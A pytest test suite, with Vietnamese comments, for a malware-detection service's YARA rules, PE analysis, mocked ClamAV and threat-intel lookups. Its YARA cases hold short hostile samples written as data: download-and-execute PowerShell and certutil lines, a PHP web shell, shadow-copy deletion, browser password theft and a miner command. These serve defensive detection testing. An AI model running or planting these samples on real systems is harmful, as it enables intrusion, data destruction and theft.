"""Test bộ engine phát hiện. Không gọi mạng thật: abuse.ch và clamd đều là bản giả lập trong test."""
import os
import re
import socketserver
import threading
import time

import pytest

from test_core import CLEAN, MALWARE, admin, server, upload, viewer  # noqa: F401
import engines
import ioc_extractor
import outbound
import threat_scoring
from engines import clamav, hashes, iocs, pe, statistics, yara_rules
from engines.base import Sample

# Ghép trong bộ nhớ, vì phần mềm diệt virus sẽ xóa file test nếu chuỗi nằm nguyên trên đĩa
EICAR = ('X5O!P%@AP[4\\PZX54(P^)7CC)7}$' + 'EICAR-STANDARD-' + 'ANTIVIRUS-TEST-FILE!$H+H*').encode()
KEYS = ('ABUSECH_AUTH_KEY', 'ABUSECH_SEND_IOCS', 'VIRUSTOTAL_API_KEY')


@pytest.fixture(autouse=True)
def isolated(monkeypatch):
    """Không dùng khóa thật trong .env và không chạm tới clamd thật trên máy."""
    for key in KEYS:
        monkeypatch.setenv(key, '')
    monkeypatch.setenv('CLAMAV_PORT', '1')
    clam()._down_until = 0
    monkeypatch.setattr(outbound.requests, 'post', lambda *a, **k: pytest.fail('gọi mạng ngoài ý muốn'))


def clam():
    return next(e for e in engines.ENGINES if e.name == 'clamav')


def scan(data):
    results = engines.run(Sample(data))
    return {r['engine']: r for r in results}, results


def score(data):
    return threat_scoring.calculate_score(engines.to_threats(scan(data)[1]))


@pytest.fixture
def clamd(monkeypatch):
    """clamd giả lập đúng giao thức zINSTREAM và zVERSION."""
    state = {'reply': 'stream: OK', 'version': 'ClamAV 1.4.3/27800/' + time.strftime('%a %b %d %H:%M:%S %Y'), 'received': None}

    class Handler(socketserver.StreamRequestHandler):
        def handle(self):
            command = b''
            while not command.endswith(b'\0'):
                command += self.rfile.read(1)
            if command == b'zVERSION\0':
                self.wfile.write(state['version'].encode() + b'\0')
                return
            body = b''
            while size := int.from_bytes(self.rfile.read(4), 'big'):
                body += self.rfile.read(size)
            state['received'] = body
            self.wfile.write(state['reply'].encode() + b'\0')

    with socketserver.ThreadingTCPServer(('127.0.0.1', 0), Handler) as tcp:
        threading.Thread(target=tcp.serve_forever, daemon=True).start()
        monkeypatch.setenv('CLAMAV_HOST', '127.0.0.1')
        monkeypatch.setenv('CLAMAV_PORT', str(tcp.server_address[1]))
        yield state
        tcp.shutdown()


class Reply:
    def __init__(self, body, status=200):
        self.body, self.status_code = body, status

    def json(self):
        return self.body


# ----- Kết luận chung -----
def test_eicar_is_detected_and_never_called_clean_without_clamav():
    by_name, results = scan(EICAR)
    assert by_name['yara']['evidence'][0]['id'] == 'BS_EICAR_Test_File'
    assert by_name['hash_list']['evidence']
    assert by_name['clamav']['status'] == 'error' and by_name['clamav']['score'] is None
    assert engines.coverage(results) == {'status': 'partial', 'failed': ['ClamAV'], 'ran': 4}
    assert score(EICAR) == threat_scoring.KNOWN_MALWARE_FLOOR


def test_disabled_lookups_are_skipped_not_failed(clamd):
    by_name, results = scan(CLEAN)
    for name in ('malwarebazaar', 'ioc_reputation', 'pe'):
        assert by_name[name]['status'] == 'skipped' and by_name[name]['score'] is None
    assert engines.coverage(results)['status'] == 'complete'


def test_one_broken_engine_does_not_stop_the_others(monkeypatch):
    def broken(sample):
        raise RuntimeError('hỏng')
    monkeypatch.setattr(next(e for e in engines.ENGINES if e.name == 'yara'), 'analyze', broken)
    by_name, results = scan(MALWARE)
    assert by_name['yara']['status'] == 'error' and by_name['yara']['score'] is None
    assert by_name['text_rules']['evidence'] and 'YARA-X' in engines.coverage(results)['failed']


def test_same_group_counts_once():
    one = {'type': 'YARA-X', 'rule': 'a', 'group': 'ransom_note', 'severity': 'High'}
    weaker = {'type': 'Luật văn bản', 'rule': 'b', 'group': 'ransom_note', 'severity': 'Low'}
    alone = threat_scoring.calculate_score([one])
    assert threat_scoring.calculate_score([one, weaker]) == threat_scoring.calculate_score([weaker, one]) == alone


# ----- YARA-X -----
YARA = yara_rules.YaraRules()
YARA_CASES = [
    ('BS_PowerShell_Hidden_Encoded', b'powershell -w hidden -enc ' + b'QUJD' * 12, b'powershell -enc QUJD'),
    ('BS_PowerShell_Download_Execute', b'IEX (New-Object Net.WebClient).DownloadString("http://x")', b'Invoke-WebRequest https://x -OutFile a.zip'),
    ('BS_WScript_Dropper', b'CreateObject("WScript.Shell") CreateObject("MSXML2.XMLHTTP") s.SaveToFile p', b'CreateObject("WScript.Shell")'),
    ('BS_LOLBin_Download', b'certutil -urlcache -split -f http://x/a.exe a.exe', b'certutil -hashfile a.exe SHA256'),
    ('BS_PHP_Web_Shell', b'<?php system($_GET["c"]); ?>', b'<?php echo htmlspecialchars($_GET["c"]); ?>'),
    ('BS_HTML_Smuggling', b'var d="' + b'QUJD' * 300 + b'";new Blob([atob(d)]);URL.createObjectURL(b);a.click()', b'new Blob([csv]);URL.createObjectURL(b);a.click()'),
    ('BS_Base64_Executable', b'x = "TVqQAAMAAAAEAAAA//8AALgA"', b'x = "TVRoZCBtdXNpYw=="'),
    ('BS_Recovery_Sabotage', b'cmd /c vssadmin.exe delete shadows /all /quiet', b'vssadmin list shadows'),
    ('BS_Ransom_Note', b'Your files have been encrypted. Pay in Bitcoin to get the decryption key.', b'All files are encrypted at rest.'),
    ('BS_Process_Injection', b'VirtualAllocEx WriteProcessMemory CreateRemoteThread', b'VirtualAlloc CreateThread'),
    ('BS_Analysis_Tool_Checks', b'ollydbg x64dbg wireshark procmon', b'wireshark procmon'),
    ('BS_Cryptominer', b'xmrig -o stratum+tcp://pool.example:3333', b'stratum of rock + tcp'),
    ('BS_Browser_Password_Theft', b'Login Data;SELECT password_value FROM logins;CryptUnprotectData', b'Login Data'),
    ('BS_PDF_Auto_Action', b'%PDF-1.7 << /OpenAction << /S /JavaScript /JS (x) >> >>', b'%PDF-1.7 << /OpenAction [1 0 R /Fit] >>'),
    ('BS_Office_Macro', bytes.fromhex('D0CF11E0A1B11AE1') + '_VBA_PROJECT'.encode('utf-16-le'), bytes.fromhex('D0CF11E0A1B11AE1')),
    ('BS_Office_Macro_OpenXML', b'PK\x03\x04[Content_Types].xml word/vbaProject.bin', b'PK\x03\x04[Content_Types].xml word/document.xml'),
    ('BS_UPX_Packed', b'MZ' + bytes(400) + b'UPX0UPX1' + bytes(700) + b'UPX!', b'MZ' + bytes(400) + b'.text'),
    ('BS_EICAR_Test_File', EICAR, b'Bai viet: ' + EICAR),
]


@pytest.mark.parametrize('rule,bad,good', YARA_CASES, ids=[c[0] for c in YARA_CASES])
def test_yara_rule_matches_and_does_not_overmatch(rule, bad, good):
    ids = lambda data: {e['id'] for e in YARA.analyze(Sample(data))['evidence']}
    assert rule in ids(bad) and rule not in ids(good)


def test_every_yara_rule_has_metadata_and_a_test():
    names = set()
    folder = os.path.join(yara_rules.RULES_DIR, 'banksecure')
    for file in os.listdir(folder):
        text = open(os.path.join(folder, file), encoding='utf-8').read()
        for name, body in re.findall(r'^rule (\w+)\n(.*?)^\}', text, re.M | re.S):
            names.add(name)
            severity = re.search(r'severity = "(\w+)"', body).group(1)
            assert severity in yara_rules.SEVERITIES and 'group = ' in body and 'description = ' in body
    YARA.info()
    assert names == {case[0] for case in YARA_CASES} and len(names) == YARA.count


def test_yara_works_from_several_threads():
    out = []
    threads = [threading.Thread(target=lambda: out.append(len(YARA.analyze(Sample(EICAR))['evidence']))) for _ in range(8)]
    [t.start() for t in threads], [t.join() for t in threads]
    assert out == [1] * 8


# ----- PE -----
@pytest.mark.skipif(os.name != 'nt', reason='cần file .exe của Windows')
def test_real_windows_program():
    data = open(os.path.join(os.environ['SystemRoot'], 'System32', 'whoami.exe'), 'rb').read()
    by_name, _ = scan(data)
    facts = by_name['pe']['facts']
    assert facts['kind'] == 'EXE' and facts['imports'] > 20 and any(s['name'] == '.text' and s['execute'] for s in facts['sections'])
    assert score(data) == 0
    for cut in (100, 300, 700, 5000):  # file bị cắt không được làm hỏng cả lượt phân tích
        assert scan(data[:cut])[0]['pe']['status'] in ('ok', 'error')


def test_broken_pe_is_an_error_not_clean():
    by_name, results = scan(b'MZ' + bytes(200))
    assert by_name['pe']['status'] == 'error' and 'Cấu trúc PE' in engines.coverage(results)['failed']


def test_pe_judges_function_groups():
    judge = lambda sections, functions: {e['id'] for e in pe.PeStructure._judge(sections, functions)}
    text = {'name': '.text', 'size': 9000, 'entropy': 6.1, 'write': False, 'execute': True}
    assert judge([text], {'IsDebuggerPresent', 'WriteProcessMemory', 'LoadLibrary'}) == set()
    assert judge([text], {'VirtualAllocEx', 'WriteProcessMemory', 'CreateRemoteThread'}) == {'pe_injection_imports'}
    assert judge([{**text, 'write': True}], set()) == {'pe_rwx_section'}
    assert judge([{**text, 'entropy': 7.9}], {'LoadLibrary', 'GetProcAddress'}) == {'pe_packed'}


# ----- Thống kê -----
def test_statistics():
    assert statistics.entropy(b'') == statistics.entropy(b'aaaa') == 0
    assert statistics.entropy(bytes(range(256))) == pytest.approx(8)
    flat = statistics.ByteStatistics().analyze(Sample(bytes(range(256)) * 10))
    assert flat['facts']['chi2'] == 0 and flat['evidence'] == []
    assert 'chi2' not in statistics.ByteStatistics().analyze(Sample(b'abc'))['facts']
    skewed = statistics.ByteStatistics().analyze(Sample(b'abcd' * 1000))
    assert skewed['facts']['p_uniform'] < 0.001


# ----- ClamAV -----
def test_clamav_receives_the_bytes_and_reports_a_match(clamd):
    data = os.urandom(200_000)
    assert scan(data)[0]['clamav']['score'] == 0 and clamd['received'] == data
    clamd['reply'] = 'stream: Win.Test.EICAR_HDB-1 FOUND'
    result = scan(CLEAN)[0]['clamav']
    assert result['evidence'][0]['group'] == 'known_malware' and result['data_version'] == '27800'
    assert score(CLEAN) == threat_scoring.KNOWN_MALWARE_FLOOR
    clamd['reply'] = 'stream: PUA.Win.Tool.X FOUND'
    assert scan(CLEAN)[0]['clamav']['evidence'][0]['group'] == 'unwanted' and score(CLEAN) == 10


def test_clamav_problem_is_not_clean(clamd):
    clamd['reply'] = 'INSTREAM size limit exceeded. ERROR'
    assert scan(CLEAN)[0]['clamav']['status'] == 'error'


def test_clamav_still_starting_is_not_ready(monkeypatch):
    """Cổng của Docker nhận kết nối rồi đóng ngay khi clamd chưa chạy."""
    class Close(socketserver.BaseRequestHandler):
        def handle(self):
            self.request.recv(100)

    with socketserver.ThreadingTCPServer(('127.0.0.1', 0), Close) as tcp:
        threading.Thread(target=tcp.serve_forever, daemon=True).start()
        monkeypatch.setenv('CLAMAV_PORT', str(tcp.server_address[1]))
        assert clam().info()['state'] == 'down'
        assert scan(CLEAN)[0]['clamav']['status'] == 'error'
        tcp.shutdown()


def test_clamav_old_database_is_flagged(clamd):
    assert clam().info()['stale'] is False
    clamd['version'] = 'ClamAV 1.4.3/27000/Mon Jan 05 08:24:37 2026'
    info = clam().info()
    assert info['stale'] is True and info['data_date'] == '2026-01-05'


# ----- Tra cứu bên ngoài -----
def test_malwarebazaar_sends_only_the_hash(monkeypatch):
    sent = []
    monkeypatch.setenv('ABUSECH_AUTH_KEY', 'khoa-thu')
    monkeypatch.setattr(outbound.requests, 'post', lambda url, **k: sent.append((url, k)) or Reply(
        {'query_status': 'ok', 'data': [{'signature': 'AgentTesla', 'first_seen': '2026-01-01'}]}))
    by_name, _ = scan(CLEAN + b' http://xau.example.org/a')
    assert by_name['malwarebazaar']['evidence'][0]['detail'] == 'AgentTesla'
    assert by_name['ioc_reputation']['status'] == 'skipped'  # cần bật riêng
    (url, call), = sent
    assert url == outbound.BAZAAR_URL and set(call['data']) == {'query', 'hash'} and call['allow_redirects'] is False


@pytest.mark.parametrize('reply', [Reply({}, 403), Reply({}, 500), Reply([]), Reply({'query_status': 'la'})])
def test_malwarebazaar_failure_is_an_error(monkeypatch, reply):
    monkeypatch.setenv('ABUSECH_AUTH_KEY', 'khoa-thu')
    monkeypatch.setattr(outbound.requests, 'post', lambda *a, **k: reply)
    assert scan(CLEAN)[0]['malwarebazaar']['status'] == 'error'


def test_ioc_lookup_keeps_private_values(monkeypatch):
    sent = []

    def post(url, **k):
        sent.append((k.get('data') or {}).get('url') or (k.get('json') or {}).get('search_term'))
        if url == outbound.URLHAUS_URL:
            return Reply({'query_status': 'ok'})
        return Reply({'query_status': 'no_result'} if url == outbound.THREATFOX_URL else {'query_status': 'hash_not_found'})
    monkeypatch.setenv('ABUSECH_AUTH_KEY', 'khoa-thu')
    monkeypatch.setenv('ABUSECH_SEND_IOCS', '1')
    monkeypatch.setattr(outbound.requests, 'post', post)
    text = b'http://xau.example.org/a http://noibo.example.org/b?token=bimat 10.0.0.5 203.0.113.77 198.41.0.4'
    result = scan(text)[0]['ioc_reputation']
    assert [e['id'] for e in result['evidence']] == ['urlhaus']
    assert 'http://xau.example.org/a' in sent and '198.41.0.4' in sent
    assert not any('bimat' in str(s) or s in ('10.0.0.5', '203.0.113.77') for s in sent)


def test_no_fake_virustotal_result(admin):  # noqa: F811
    result = upload(admin, CLEAN)['analysis_result']
    assert 'virustotal' not in result
    assert admin.post('/api/virustotal-check', json={'hash': '0' * 64}).status_code == 503


# ----- Trích xuất chỉ dấu -----
def test_utf16_strings_in_binaries_are_read():
    data = b'\0\1' + 'http://an.example.org/x'.encode('utf-16-le')
    assert [u['url'] for u in Sample(data).iocs['urls']] == ['http://an.example.org/x']


def test_file_names_and_random_text_are_not_indicators():
    found = ioc_extractor.IOCExtractor().extract_all('kernel32.dll server.js 185.153.1.2 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNb')
    assert found['domains'] == [] and found['crypto_wallets']['bitcoin'] == [] and found['suspicious_indicators'] == []
    real = ioc_extractor.IOCExtractor().extract_all('a\nb\n1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa\nhttp://x.example.org/\n')
    assert len(real['crypto_wallets']['bitcoin']) == 1 and real['urls'][0]['line'] == 4


@pytest.mark.parametrize('piece', ['HKEY_', 'a@', 'a.'])
def test_hostile_text_finishes_in_time(piece):
    start = time.perf_counter()
    ioc_extractor.IOCExtractor().extract_all(piece * (1_000_000 // len(piece)))
    assert time.perf_counter() - start < 15


# ----- Qua API -----
def test_upload_returns_every_engine(viewer):  # noqa: F811
    result = upload(viewer, EICAR, 'eicar.com')['analysis_result']
    assert [r['engine'] for r in result['engines']] == [e.name for e in engines.ENGINES]
    assert result['threat_level'] == 90 and result['is_malicious'] and result['coverage']['status'] == 'partial'
    assert result['details']['file_size'] == len(EICAR)


def test_admin_sees_real_engine_status(admin, viewer, clamd):  # noqa: F811
    assert viewer.get('/api/admin/system').status_code == 403
    rows = {d['name']: d for d in admin.get('/api/admin/system').get_json()['system']['detectors']}
    assert rows['clamav']['state'] == 'ready' and rows['clamav']['data_version'] == '27800'
    assert rows['malwarebazaar']['state'] == 'off' and rows['yara']['version']
